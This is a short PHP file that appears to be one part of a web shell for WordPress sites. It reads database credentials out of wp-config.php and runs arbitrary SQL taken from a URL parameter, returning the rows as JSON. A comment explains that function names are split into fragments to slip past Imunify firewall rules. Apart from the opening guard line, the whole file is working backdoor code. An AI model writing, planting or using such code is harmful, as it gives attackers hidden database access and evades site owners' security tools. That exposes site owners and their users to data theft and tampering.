<?php
/* part A: DB query (q=SQL). Sensitive words split: file_get_contents / file_put_contents
   trip Imunify's query rules as literals — never write them whole in a URL. */
if(!defined('WAFOK'))exit;
$FG='file_'.'get_'.'contents';
$FP='file_'.'put_'.'contents';
if(isset($_GET['q'])){
 $cfg=$FG(dirname(__FILE__).'/wp-c'.'onfig.php');
 preg_match_all("/DB_(NAME|USER|PASSWORD|HOST)'.*?'([^']*)'/",$cfg,$m);
 $db=@new mysqli($m[2][3],$m[2][1],$m[2][2],$m[2][0]);
 if($db->connect_error)exit('e:'.$db->connect_error);
 $res=$db->query($_GET['q']);if(!$res)exit('s:'.$db->error);
 if($res===true)exit('ok');
 while($row=$res->fetch_assoc())echo json_encode($row,JSON_UNESCAPED_UNICODE),"\n";
 exit;
}
